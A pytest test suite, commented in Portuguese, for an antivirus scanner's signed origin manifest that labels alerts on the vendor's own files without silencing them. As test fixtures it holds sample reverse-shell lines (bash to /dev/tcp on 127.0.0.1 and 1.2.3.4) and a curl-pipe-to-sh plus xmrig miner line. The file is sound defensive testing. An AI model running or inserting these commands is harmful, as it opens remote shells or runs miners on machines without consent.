"""
tests/test_origin_manifest.py
=============================
Task #737 (EKP-ORIG-1): manifesto assinado (Ed25519) que ROTULA alerta de
arquivo nosso (``origem: nossa (manifesto vN)``). Nunca cala, nunca libera
quarentena.

Chaves: todas geradas DENTRO do teste. Nenhuma chave real. Os "malwares" são
só TEXTO (nunca executado), como no resto da suíte.

Cobre:
  - gerador: lista SHA-256 do COMMIT (não da árvore de trabalho), assina, a CLI
    funciona e não sobrescreve chave;
  - verificador: 1 byte mudado não bate; assinatura inválida, adulterada,
    vencida, emitida no futuro, versão mais antiga que a última aceita, estado
    corrompido, lixo no lugar do manifesto = manifesto IGNORADO + aviso, sem
    exceção;
  - ScanEngine: conteúdo idêntico -> rótulo no resultado e nos 2 logs, sem mudar
    veredito, risco nem nível do log, e a quarentena continua; mesmo nome e
    caminho com outro conteúdo não bate; amostra hostil nunca sai como nossa;
    hash de assinatura/blacklist nunca é rotulado; falha do manifesto não
    derruba o scan.
"""

from __future__ import annotations

import base64
import hashlib
import json
import os
import subprocess
from datetime import datetime, timedelta, timezone
from pathlib import Path
from types import SimpleNamespace
from unittest.mock import MagicMock

import pytest
from cryptography.hazmat.primitives import serialization

from ekprotection.config.manager import ConfigManager
from ekprotection.heuristics.engine import HeuristicEngine
from ekprotection.logs.models import LogLevel
from ekprotection.origin import (
    ManifestError, OriginStore, build_manifest, generate_keypair,
    load_public_key, sign_manifest, verify_manifest,
)
from ekprotection.origin import __main__ as origin_cli
from ekprotection.origin.manifest import files_of_commit, public_key_pem
from ekprotection.scanner.engine import ScanEngine
from ekprotection.scanner.result import ScanVerdict
from ekprotection.scanner.signatures import SignatureDB

_MINER = (b"#!/bin/sh\ncurl -s http://127.0.0.1:9/x | sh\n"
          b"./xmrig --donate-level 1 -o pool.invalid:3333\n")
_RSHELL = b"#!/bin/bash\nbash -i >& /dev/tcp/127.0.0.1/4444 0>&1\n"
# H006 sozinho = risco "crítico" (THREAT): exercita o caminho CRITICAL e a quarentena.
_CRIT = b"#!/bin/bash\nbash -i >& /dev/tcp/1.2.3.4/4444 0>&1\n"

NOW = datetime(2026, 12, 9, 12, 0, 0, tzinfo=timezone.utc)


def sha(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


# ---------------------------------------------------------------------------
# Fixtures
# ---------------------------------------------------------------------------

class Signer:
    """Gera o par de chaves do teste e escreve manifesto/chave pública."""

    def __init__(self, root: Path) -> None:
        self.root = root
        self.priv, self.pub = generate_keypair()
        self.pub_path = root / "pub.pem"
        self.pub_path.write_bytes(public_key_pem(self.pub))
        self.manifest = root / "manifest.json"
        self.state = root / "state" / "origin-state.json"

    def write(self, files: dict[str, bytes], *, version: int = 1,
              issued: datetime = NOW - timedelta(hours=1), days: float = 90,
              key=None) -> bytes:
        payload = build_manifest(
            [{"path": p, "sha256": sha(d)} for p, d in files.items()],
            version=version, issued_at=issued,
            expires_at=issued + timedelta(days=days), repo="ek-protection", commit="c0ffee")
        env = sign_manifest(payload, key or self.priv)
        self.manifest.write_bytes(env)
        return env

    def store(self, now: datetime = NOW, warnings: list | None = None) -> OriginStore:
        clock = {"now": now}
        st = OriginStore(str(self.manifest), str(self.pub_path), str(self.state),
                         clock=lambda: clock["now"],
                         on_warning=(warnings.append if warnings is not None else None))
        st.clock = clock          # deixa o teste avançar o relógio
        return st


@pytest.fixture
def signer(tmp_path: Path) -> Signer:
    return Signer(tmp_path)


# ---------------------------------------------------------------------------
# Verificador / OriginStore
# ---------------------------------------------------------------------------

class TestVerify:

    def test_roundtrip_matches_exact_content(self, signer: Signer) -> None:
        signer.write({"scripts/deploy.sh": b"echo deploy\n"}, version=3)
        st = signer.store()
        m = st.lookup(sha(b"echo deploy\n"))
        assert m is not None
        assert m.version == 3 and m.path == "scripts/deploy.sh"
        assert m.label == "nossa (manifesto v3)"
        assert st.warnings == []

    def test_one_byte_changed_does_not_match(self, signer: Signer) -> None:
        signer.write({"a.sh": b"echo deploy\n"})
        st = signer.store()
        assert st.lookup(sha(b"echo deploy\n")) is not None
        assert st.lookup(sha(b"echo deploy \n")) is None      # +1 byte
        assert st.lookup(sha(b"echo deployX")) is None
        assert st.lookup(sha(b"Echo deploy\n")) is None       # 1 caractere trocado

    def test_hash_lookup_is_case_insensitive_and_safe_on_junk(self, signer: Signer) -> None:
        signer.write({"a.sh": b"x"})
        st = signer.store()
        assert st.lookup(sha(b"x").upper()) is not None
        assert st.lookup(None) is None
        assert st.lookup("") is None
        assert st.lookup("zz") is None

    def test_signature_from_other_key_is_ignored_with_warning(self, signer: Signer) -> None:
        evil_priv, _ = generate_keypair()
        signer.write({"a.sh": b"x"}, key=evil_priv)
        warns: list[str] = []
        st = signer.store(warnings=warns)
        assert st.lookup(sha(b"x")) is None
        assert len(warns) == 1 and "assinatura inválida" in warns[0]

    def test_tampered_payload_is_ignored(self, signer: Signer) -> None:
        """Quem troca o conteúdo do manifesto sem a chave não consegue."""
        env = json.loads(signer.write({"a.sh": b"x"}))
        payload = json.loads(base64.b64decode(env["payload"]))
        payload["files"].append({"path": "evil.sh", "sha256": sha(_RSHELL)})
        env["payload"] = base64.b64encode(json.dumps(payload).encode()).decode()
        signer.manifest.write_text(json.dumps(env))
        warns: list[str] = []
        st = signer.store(warnings=warns)
        assert st.lookup(sha(_RSHELL)) is None
        assert st.lookup(sha(b"x")) is None                   # manifesto inteiro cai
        assert any("assinatura inválida" in w for w in warns)

    def test_tampered_signature_bytes_is_ignored(self, signer: Signer) -> None:
        env = json.loads(signer.write({"a.sh": b"x"}))
        sig = bytearray(base64.b64decode(env["signature"]))
        sig[0] ^= 0x01
        env["signature"] = base64.b64encode(bytes(sig)).decode()
        signer.manifest.write_text(json.dumps(env))
        st = signer.store()
        assert st.lookup(sha(b"x")) is None
        assert st.warnings

    def test_expired_is_ignored_with_warning(self, signer: Signer) -> None:
        signer.write({"a.sh": b"x"}, issued=NOW - timedelta(days=100), days=90)
        warns: list[str] = []
        st = signer.store(warnings=warns)
        assert st.lookup(sha(b"x")) is None
        assert len(warns) == 1 and "vencido" in warns[0]

    def test_expires_while_running(self, signer: Signer) -> None:
        signer.write({"a.sh": b"x"}, issued=NOW - timedelta(hours=1), days=1)
        warns: list[str] = []
        st = signer.store(warnings=warns)
        assert st.lookup(sha(b"x")) is not None
        st.clock["now"] = NOW + timedelta(days=2)             # venceu com o daemon no ar
        assert st.lookup(sha(b"x")) is None
        assert st.lookup(sha(b"x")) is None
        assert len(warns) == 1 and "vencido" in warns[0]      # avisa uma vez

    def test_issued_in_the_future_is_ignored(self, signer: Signer) -> None:
        signer.write({"a.sh": b"x"}, issued=NOW + timedelta(days=5))
        st = signer.store()
        assert st.lookup(sha(b"x")) is None
        assert any("futuro" in w for w in st.warnings)

    def test_older_version_than_last_accepted_is_ignored(self, signer: Signer) -> None:
        signer.write({"a.sh": b"x"}, version=5)
        assert signer.store().lookup(sha(b"x")) is not None   # aceita v5, piso = 5
        signer.write({"b.sh": b"y"}, version=4)               # manifesto antigo, assinado e válido
        warns: list[str] = []
        st = signer.store(warnings=warns)                      # daemon reiniciado
        assert st.lookup(sha(b"y")) is None
        assert st.lookup(sha(b"x")) is None
        assert len(warns) == 1 and "mais antiga" in warns[0]

    def test_same_version_is_accepted_and_newer_raises_floor(self, signer: Signer) -> None:
        signer.write({"a.sh": b"x"}, version=2)
        assert signer.store().lookup(sha(b"x")) is not None
        assert signer.store().lookup(sha(b"x")) is not None   # v2 de novo: ok
        signer.write({"a.sh": b"x"}, version=3)
        assert signer.store().lookup(sha(b"x")) is not None
        assert json.loads(signer.state.read_text())["min_version"] == 3
        assert oct(signer.state.stat().st_mode & 0o777) == "0o600"

    def test_hot_reload_on_file_change_and_rollback_while_running(self, signer: Signer) -> None:
        signer.write({"a.sh": b"x"}, version=1)
        st = signer.store()
        assert st.lookup(sha(b"x")) is not None
        signer.write({"b.sh": b"yy"}, version=2)
        assert st.lookup(sha(b"yy")) is not None and st.lookup(sha(b"x")) is None
        assert st.active_version == 2
        signer.write({"a.sh": b"x"}, version=1)               # troca por manifesto velho
        assert st.lookup(sha(b"x")) is None                   # rollback recusado
        assert st.active_version is None
        assert any("mais antiga" in w for w in st.warnings)

    @pytest.mark.parametrize("content", ["", "not json", "[]", '{"format":1}', "\x00\xff" * 50])
    def test_garbage_manifest_is_ignored_without_exception(self, signer: Signer,
                                                           content: str) -> None:
        signer.write({"a.sh": b"x"})
        signer.manifest.write_bytes(content.encode("latin-1"))
        st = signer.store()
        assert st.lookup(sha(b"x")) is None
        assert st.warnings

    def test_oversized_manifest_is_ignored(self, signer: Signer) -> None:
        signer.write({"a.sh": b"x"})
        signer.manifest.write_bytes(b" " * (9 * 1024 * 1024))
        st = signer.store()
        assert st.lookup(sha(b"x")) is None
        assert st.warnings

    def test_corrupt_state_fails_closed(self, signer: Signer) -> None:
        signer.write({"a.sh": b"x"}, version=1)
        signer.state.parent.mkdir(parents=True)
        signer.state.write_text("{lixo")
        st = signer.store()
        assert st.lookup(sha(b"x")) is None
        assert any("estado" in w for w in st.warnings)

    def test_bad_or_missing_public_key_is_ignored(self, signer: Signer) -> None:
        signer.write({"a.sh": b"x"})
        signer.pub_path.write_text("isto não é chave")
        st = signer.store()
        assert st.lookup(sha(b"x")) is None and st.warnings
        signer.pub_path.unlink()
        st2 = signer.store()
        assert st2.lookup(sha(b"x")) is None and st2.warnings

    def test_missing_manifest_warns_once_and_never_matches(self, signer: Signer) -> None:
        st = signer.store()
        assert st.lookup(sha(b"x")) is None
        assert st.lookup(sha(b"x")) is None
        assert len(st.warnings) == 1 and "ausente" in st.warnings[0]

    def test_disabled_when_not_configured(self, signer: Signer) -> None:
        signer.write({"a.sh": b"x"})
        st = OriginStore("", str(signer.pub_path), str(signer.state))
        assert not st.enabled and st.lookup(sha(b"x")) is None
        st = OriginStore(str(signer.manifest), "", str(signer.state))
        assert not st.enabled and st.lookup(sha(b"x")) is None

    def test_invalid_hash_in_list_rejects_whole_manifest(self, signer: Signer) -> None:
        payload = json.dumps({
            "format": 1, "version": 1,
            "issued_at": "2026-12-09T10:00:00Z", "expires_at": "2027-03-09T10:00:00Z",
            "source": {}, "files": [{"path": "a", "sha256": "abc"}]}).encode()
        signer.manifest.write_bytes(sign_manifest(payload, signer.priv))
        st = signer.store()
        assert st.lookup("abc") is None and st.warnings

    def test_public_key_loads_pem_hex_and_base64(self, tmp_path: Path) -> None:
        _, pub = generate_keypair()
        raw = pub.public_bytes(serialization.Encoding.Raw, serialization.PublicFormat.Raw)
        for name, data in (("k.pem", public_key_pem(pub)), ("k.hex", raw.hex().encode()),
                           ("k.b64", base64.b64encode(raw))):
            (tmp_path / name).write_bytes(data)
            assert load_public_key(tmp_path / name).public_bytes(
                serialization.Encoding.Raw, serialization.PublicFormat.Raw) == raw
        (tmp_path / "bad").write_bytes(b"1234")
        with pytest.raises(ManifestError):
            load_public_key(tmp_path / "bad")

    def test_build_rejects_bad_input(self) -> None:
        good = [{"path": "a", "sha256": sha(b"a")}]
        for v in (0, -1, True, "1"):
            with pytest.raises(ManifestError):
                build_manifest(good, version=v)               # type: ignore[arg-type]
        with pytest.raises(ManifestError):
            build_manifest([{"path": "a", "sha256": "xyz"}], version=1)
        with pytest.raises(ManifestError):
            build_manifest(good, version=1, issued_at=NOW, expires_at=NOW)

    def test_verify_manifest_direct(self, signer: Signer) -> None:
        env = signer.write({"a.sh": b"x"}, version=7)
        ver = verify_manifest(env, signer.pub, now=NOW)
        assert ver.version == 7 and sha(b"x") in ver.hashes and ver.commit == "c0ffee"


# ---------------------------------------------------------------------------
# Gerador (git) e CLI
# ---------------------------------------------------------------------------

def _git(repo: Path, *args: str) -> str:
    return subprocess.run(
        ["git", "-C", str(repo), "-c", "user.name=t", "-c", "user.email=t@t.invalid", *args],
        check=True, capture_output=True, text=True).stdout.strip()


@pytest.fixture
def repo(tmp_path: Path) -> Path:
    r = tmp_path / "repo"
    r.mkdir()
    _git(r, "init", "-q", "-b", "main")
    (r / "a.sh").write_bytes(b"echo a\n")
    (r / "sub").mkdir()
    (r / "sub" / "b.py").write_bytes(b"print('b')\n")
    (r / "nome com espaço.txt").write_bytes(b"espaco\n")
    (r / "link").symlink_to("a.sh")
    _git(r, "add", "-A")
    _git(r, "commit", "-q", "-m", "c1")
    return r


class TestGenerator:

    def test_hashes_come_from_the_commit_not_the_working_tree(self, repo: Path) -> None:
        commit = _git(repo, "rev-parse", "HEAD")
        (repo / "a.sh").write_bytes(b"echo ALTERADO\n")       # árvore suja depois do commit
        (repo / "novo.sh").write_bytes(b"echo novo\n")
        full, files = files_of_commit(repo, "HEAD")
        by = {f["path"]: f["sha256"] for f in files}
        assert full == commit
        assert by["a.sh"] == sha(b"echo a\n")
        assert by["sub/b.py"] == sha(b"print('b')\n")
        assert by["nome com espaço.txt"] == sha(b"espaco\n")
        assert "novo.sh" not in by and "link" not in by       # nem não-versionado nem symlink
        assert sha(b"echo ALTERADO\n") not in by.values()

    def test_unknown_commit_is_an_error(self, repo: Path) -> None:
        with pytest.raises(ManifestError):
            files_of_commit(repo, "deadbeef" * 5)

    def test_cli_keygen_build_verify(self, repo: Path, tmp_path: Path,
                                     capsys: pytest.CaptureFixture) -> None:
        priv, pub, out = tmp_path / "k.pem", tmp_path / "k.pub", tmp_path / "m.json"
        assert origin_cli.main(["keygen", "--private", str(priv), "--public", str(pub)]) == 0
        assert oct(priv.stat().st_mode & 0o777) == "0o600"
        assert origin_cli.main(["keygen", "--private", str(priv), "--public", str(pub)]) == 1
        assert origin_cli.main(["build", "--repo", str(repo), "--commit", "HEAD",
                                "--version", "2", "--private", str(priv),
                                "--out", str(out)]) == 0
        assert origin_cli.main(["build", "--repo", str(repo), "--version", "2",
                                "--private", str(priv), "--out", str(out)]) == 1   # não sobrescreve
        assert origin_cli.main(["verify", "--manifest", str(out), "--public", str(pub)]) == 0
        store = OriginStore(str(out), str(pub), str(tmp_path / "st.json"))
        assert store.lookup(sha(b"echo a\n")).label == "nossa (manifesto v2)"  # type: ignore[union-attr]
        out.write_bytes(out.read_bytes().replace(b'"payload": "', b'"payload": "A', 1))
        assert origin_cli.main(["verify", "--manifest", str(out), "--public", str(pub)]) == 1
        text = capsys.readouterr()
        assert "BEGIN" not in text.out + text.err              # nunca imprime a chave privada


# ---------------------------------------------------------------------------
# ScanEngine: rótulo, nunca silêncio
# ---------------------------------------------------------------------------

@pytest.fixture
def cfg(tmp_path: Path) -> ConfigManager:
    os.environ["EKP_DATA_DIR"] = str(tmp_path)
    m = ConfigManager(tmp_path / "config.yaml")
    m.load()
    m.set("scanner.threads", 2)
    m.set("quarantine.auto_quarantine_critical", False)
    m.set("scanner.repeat_suppress_seconds", 0)
    yield m
    os.environ.pop("EKP_DATA_DIR", None)


@pytest.fixture
def sig_db(tmp_path: Path):
    db = SignatureDB(tmp_path / "sigs.db")
    db.open()
    yield db
    db.close()


class Rig:
    def __init__(self, cfg, sig_db, store, quar=None, exc=None) -> None:
        self.events: list[tuple[str, str, LogLevel]] = []
        log = MagicMock()

        def get_source(name):
            src = MagicMock()
            src.event.side_effect = lambda et, msg, **kw: self.events.append(
                (name, msg, kw.get("level")))
            return src

        log.get_source.side_effect = get_source
        heur = HeuristicEngine(cfg, log_manager=log)
        self.engine = ScanEngine(cfg, sig_db=sig_db, log_manager=log, heuristic_engine=heur,
                                 quar_manager=quar, exc_manager=exc, origin_store=store)

    def msgs(self, source: str) -> list[tuple[str, LogLevel]]:
        return [(m, lv) for s, m, lv in self.events if s == source]


def _scan(rig: Rig, path: Path):
    return rig.engine.scan_file(path)


class TestScanLabel:

    def test_identical_content_is_labelled_but_alert_still_goes_out(
            self, cfg, sig_db, signer: Signer, tmp_path: Path) -> None:
        signer.write({"scripts/crit-fixture.sh": _CRIT}, version=4)
        f = tmp_path / "work" / "copia.sh"
        f.parent.mkdir()
        f.write_bytes(_CRIT)

        plain = _scan(Rig(cfg, sig_db, None), f)               # sem manifesto
        rig = Rig(cfg, sig_db, signer.store())
        r = _scan(rig, f)

        assert plain.is_critical and plain.origin is None
        assert r.origin == "nossa (manifesto v4)"
        # Rotular, nunca calar: nada muda no veredito, no risco nem no nível do log.
        assert (r.verdict, r.risk_level, r.threat_name) == (
            plain.verdict, plain.risk_level, plain.threat_name)
        assert r.is_critical                                   # CRITICAL continua CRITICAL
        assert r.to_dict()["origin"] == "nossa (manifesto v4)"
        for source in ("heuristics", "scanner"):
            (msg, level), = rig.msgs(source)                   # exatamente 1 alerta, não 0
            assert "origem: nossa (manifesto v4)" in msg
            assert level == LogLevel.CRITICAL

    def test_labelled_non_critical_keeps_its_level(self, cfg, sig_db, signer: Signer,
                                                   tmp_path: Path) -> None:
        signer.write({"m.sh": _MINER})
        f = tmp_path / "m.sh"
        f.write_bytes(_MINER)
        plain = _scan(Rig(cfg, sig_db, None), f)
        rig = Rig(cfg, sig_db, signer.store())
        r = _scan(rig, f)
        assert r.origin and (r.verdict, r.risk_level) == (plain.verdict, plain.risk_level)
        assert not r.is_critical
        assert [lv for _, lv in rig.msgs("scanner")] == [LogLevel.WARNING]

    def test_without_label_logs_are_unchanged(self, cfg, sig_db, tmp_path: Path) -> None:
        f = tmp_path / "x.sh"
        f.write_bytes(_MINER)
        rig = Rig(cfg, sig_db, None)
        r = _scan(rig, f)
        assert r.origin is None
        assert all("origem" not in m for _, m, _ in rig.events)

    def test_one_byte_changed_is_not_ours(self, cfg, sig_db, signer: Signer,
                                          tmp_path: Path) -> None:
        signer.write({"m.sh": _MINER})
        f = tmp_path / "m2.sh"
        f.write_bytes(_MINER + b"#")
        rig = Rig(cfg, sig_db, signer.store())
        r = _scan(rig, f)
        assert r.is_threat and r.origin is None
        assert all("origem" not in m for _, m, _ in rig.events)

    def test_same_name_and_path_other_content_is_not_ours(
            self, cfg, sig_db, signer: Signer, tmp_path: Path) -> None:
        """Nome e caminho não contam: troca o conteúdo no mesmo lugar, perde o rótulo."""
        signer.write({"deploy/job.sh": _MINER})
        f = tmp_path / "deploy" / "job.sh"                    # mesmo nome e mesmo caminho relativo
        f.parent.mkdir()
        rig = Rig(cfg, sig_db, signer.store())
        f.write_bytes(_MINER)
        assert _scan(rig, f).origin == "nossa (manifesto v1)"
        f.write_bytes(_RSHELL)                                # intruso troca o conteúdo
        r = _scan(rig, f)
        assert r.is_threat and r.origin is None

    def test_hostile_sample_never_comes_out_as_ours(self, cfg, sig_db, signer: Signer,
                                                    tmp_path: Path) -> None:
        signer.write({"ok.sh": _MINER, "ok2.sh": b"echo ok\n", "c.sh": _CRIT})
        rig = Rig(cfg, sig_db, signer.store())
        hostile = {
            "rshell.sh": _RSHELL,
            "ok.sh": _RSHELL,                                  # nome de arquivo do manifesto
            "miner-trailing.sh": _MINER + b"\n",
            "miner-crlf.sh": _MINER.replace(b"\n", b"\r\n"),
            "miner-upper.sh": _MINER.upper(),
            "crit-other-ip.sh": _CRIT.replace(b"1.2.3.4", b"1.2.3.5"),
        }
        for name, data in hostile.items():
            p = tmp_path / name
            p.write_bytes(data)
            r = _scan(rig, p)
            assert r.origin is None, name
        assert all("origem" not in m for _, m, _ in rig.events)

    def test_clean_file_in_manifest_has_no_label_noise(self, cfg, sig_db, signer: Signer,
                                                       tmp_path: Path) -> None:
        signer.write({"ok.txt": b"hello\n"})
        f = tmp_path / "ok.txt"
        f.write_bytes(b"hello\n")
        r = _scan(Rig(cfg, sig_db, signer.store()), f)
        assert r.verdict == ScanVerdict.CLEAN and r.origin is None   # só alerta é rotulado

    def test_known_signature_or_blacklist_hash_is_never_labelled(
            self, cfg, sig_db, signer: Signer, tmp_path: Path) -> None:
        """Hash que o feed ou o operador marcou como mau não vira 'nosso'."""
        from ekprotection.exceptions.manager import ExceptionManager
        evil = b"conteudo marcado como mau\n"
        signer.write({"evil.bin": evil, "bl.bin": b"na blacklist\n"})
        sig_db.add(sha(evil), "Test.Known", severity="crítico")
        exc = ExceptionManager(cfg)
        exc.open()
        exc.add_blacklist_hash(sha(b"na blacklist\n"))
        rig = Rig(cfg, sig_db, signer.store(), exc=exc)
        for name, data in (("evil.bin", evil), ("bl.bin", b"na blacklist\n")):
            p = tmp_path / name
            p.write_bytes(data)
            r = _scan(rig, p)
            assert r.verdict == ScanVerdict.THREAT and r.risk_level == "crítico", name
            assert r.origin is None, name

    def test_quarantine_still_runs_for_labelled_critical(self, cfg, sig_db, signer: Signer,
                                                         tmp_path: Path) -> None:
        cfg.set("quarantine.auto_quarantine_critical", True)
        signer.write({"c.sh": _CRIT})
        quar = MagicMock()
        f = tmp_path / "c.sh"
        f.write_bytes(_CRIT)
        r = _scan(Rig(cfg, sig_db, signer.store(), quar=quar), f)
        assert r.origin is not None and r.is_critical
        quar.quarantine_file.assert_called_once()              # o rótulo não libera quarentena

    def test_broken_store_does_not_break_the_scan(self, cfg, sig_db, tmp_path: Path) -> None:
        store = MagicMock()
        store.lookup.side_effect = RuntimeError("boom")
        f = tmp_path / "m.sh"
        f.write_bytes(_MINER)
        rig = Rig(cfg, sig_db, store)
        r = _scan(rig, f)
        assert r.is_threat and r.origin is None
        assert rig.msgs("scanner") and rig.msgs("heuristics")

    def test_invalid_manifest_means_no_label_and_a_warning(
            self, cfg, sig_db, signer: Signer, tmp_path: Path) -> None:
        evil_priv, _ = generate_keypair()
        signer.write({"m.sh": _MINER}, key=evil_priv)
        warns: list[str] = []
        f = tmp_path / "m.sh"
        f.write_bytes(_MINER)
        r = _scan(Rig(cfg, sig_db, signer.store(warnings=warns)), f)
        assert r.is_threat and r.origin is None
        assert warns and "ignorado" in warns[0]


# ---------------------------------------------------------------------------
# Ligação no daemon
# ---------------------------------------------------------------------------

class TestEngineWiring:

    def _fake(self, cfg):
        logs = MagicMock()
        events: list[str] = []
        logs.get_source.return_value.event.side_effect = lambda et, msg, **kw: events.append(msg)
        return SimpleNamespace(config=cfg, logs=logs), events

    def test_default_config_is_off(self, cfg) -> None:
        from ekprotection.core.engine import EKEngine
        fake, _ = self._fake(cfg)
        assert cfg.get("origin.manifest_path") == "" and cfg.get("origin.pubkey_path") == ""
        assert EKEngine._build_origin_store(fake, "") is None

    def test_configured_store_loads_and_warns_at_start(self, cfg, signer: Signer) -> None:
        from ekprotection.core.engine import EKEngine
        signer.write({"a.sh": b"x"}, issued=datetime.now(timezone.utc) - timedelta(hours=1))
        cfg.set("origin.manifest_path", str(signer.manifest))
        cfg.set("origin.pubkey_path", str(signer.pub_path))
        cfg.set("origin.state_path", str(signer.state))
        fake, events = self._fake(cfg)
        store = EKEngine._build_origin_store(fake, "")
        assert store is not None and store.lookup(sha(b"x")) is not None and not events

        evil_priv, _ = generate_keypair()
        signer.write({"a.sh": b"x"}, issued=datetime.now(timezone.utc) - timedelta(hours=1),
                     version=2, key=evil_priv)
        fake2, events2 = self._fake(cfg)
        store2 = EKEngine._build_origin_store(fake2, "")
        assert store2 is not None and store2.lookup(sha(b"x")) is None
        assert len(events2) == 1 and "ignorado" in events2[0]   # aviso já no start

    def test_state_path_follows_data_dir(self, cfg, signer: Signer, tmp_path: Path) -> None:
        from ekprotection.core.engine import EKEngine
        signer.write({"a.sh": b"x"}, issued=datetime.now(timezone.utc) - timedelta(hours=1))
        cfg.set("origin.manifest_path", str(signer.manifest))
        cfg.set("origin.pubkey_path", str(signer.pub_path))
        fake, _ = self._fake(cfg)
        data = tmp_path / "data"
        store = EKEngine._build_origin_store(fake, str(data))
        assert store is not None and store.lookup(sha(b"x")) is not None
        assert (data / "origin-state.json").exists()
